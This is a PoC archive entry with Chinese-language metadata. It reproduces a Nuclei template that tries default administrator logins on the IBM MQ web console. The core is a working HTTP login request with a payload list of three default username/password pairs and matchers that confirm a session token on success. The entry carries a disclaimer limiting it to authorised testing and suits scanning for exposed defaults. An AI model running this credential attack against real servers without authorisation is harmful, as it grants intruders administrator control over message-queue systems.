---
title: 'ibm-mqseries-default-login: IBM MQSeries Web Console Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: IBM MQSeries
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-mqseries-default-login.yaml
biupoc_url: https://poc.biu.life/ti/MTFhT1zuDUJo0cObaNmEf8aRtBl-lZB56A1uZc9N4kmOrKXrbmQB5T6ITfJ0YN2f2OhKvVHm9CbAjwBuDDWz7OdVnBklFZ6ViwU-LiO61wrF
references:
- https://developer.ibm.com/tutorials/mq-setting-up-using-ibm-mq-console/
- https://www.ibm.com/docs/en/ibm-mq/9.4.x?topic=console-getting-started-mq
- https://community.ibm.com/community/user/discussion/change-password-for-mq-web-console-user
- https://github.com/ibm-messaging/mq-helm/issues/87
- https://mqseries.net/phpBB/viewtopic.php?t=78765
- https://stackoverflow.com/questions/44198338/ibm-websphere-mq-ui-login-issue
- https://www.ibm.com/docs/en/ibm-mq/9.3.x?topic=console-getting-started-mq
- https://ibmintegration.wordpress.com/2017/06/09/getting-started-with-websphere-mq-rest-api-mq-web-console-9-0-2-0/
- https://s4e.io/tools/ibm-mqseries-default-login-scanner
- https://www.ibm.com/docs/SSFKSJ_9.2.0/com.ibm.mq.adm.doc/q127580_.htm
---

# ibm-mqseries-default-login: IBM MQSeries Web Console Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MTFhT1zuDUJo0cObaNmEf8aRtBl-lZB56A1uZc9N4kmOrKXrbmQB5T6ITfJ0YN2f2OhKvVHm9CbAjwBuDDWz7OdVnBklFZ6ViwU-LiO61wrF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IBM MQSeries
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

IBM MQ and REST API default admin credentials were discovered. An unauthenticated, remote attacker can exploit this gain privileged or administrator access to the system.

## PoC

```yaml
id: ibm-mqseries-default-login

info:
  name: IBM MQSeries Web Console Default Login
  author: righettod
  severity: high
  description: IBM MQ and REST API default admin credentials were discovered. An unauthenticated, remote attacker can exploit this gain privileged or administrator access to the system.
  reference:
    - https://github.com/ibm-messaging/mq-container/blob/master/etc/mqm/mq.htpasswd
    - https://vulners.com/nessus/IBM_MQ_DEFAULT_CREDENTIALS.NASL
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 3
  tags: ibm,default-login,vuln

http:
  - raw:
      - |
        POST /ibmmq/console/j_security_check HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Referer: {{RootURL}}/ibmmq/console/login.html

        j_username={{username}}&j_password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
        - app
        - mqadmin
      password:
        - passw0rd
        - passw0rd
        - mqadmin

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - "LtpaToken2_"

      - type: status
        status:
          - 302
# digest: 4a0a004730450221009ee6726fdf0ed109eeeb4520c75bf255c14e1ea6254b278afec0635c7f498d0602207b1d6aaed810a78ab5a6659a4bfea253f71245431d6911c4984417becbfa0b25:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ibm-mqseries-default-login-ibm-mqseries-web-console-default-login.yaml`](../../pocs/2025/2025_ibm-mqseries-default-login-ibm-mqseries-web-console-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ibm/ibm-mqseries-default-login.yaml
- https://developer.ibm.com/tutorials/mq-setting-up-using-ibm-mq-console/
- https://www.ibm.com/docs/en/ibm-mq/9.4.x?topic=console-getting-started-mq
- https://community.ibm.com/community/user/discussion/change-password-for-mq-web-console-user
- https://github.com/ibm-messaging/mq-helm/issues/87
- https://mqseries.net/phpBB/viewtopic.php?t=78765
- https://stackoverflow.com/questions/44198338/ibm-websphere-mq-ui-login-issue
- https://www.ibm.com/docs/en/ibm-mq/9.3.x?topic=console-getting-started-mq
- https://ibmintegration.wordpress.com/2017/06/09/getting-started-with-websphere-mq-rest-api-mq-web-console-9-0-2-0/
- https://s4e.io/tools/ibm-mqseries-default-login-scanner
- https://www.ibm.com/docs/SSFKSJ_9.2.0/com.ibm.mq.adm.doc/q127580_.htm
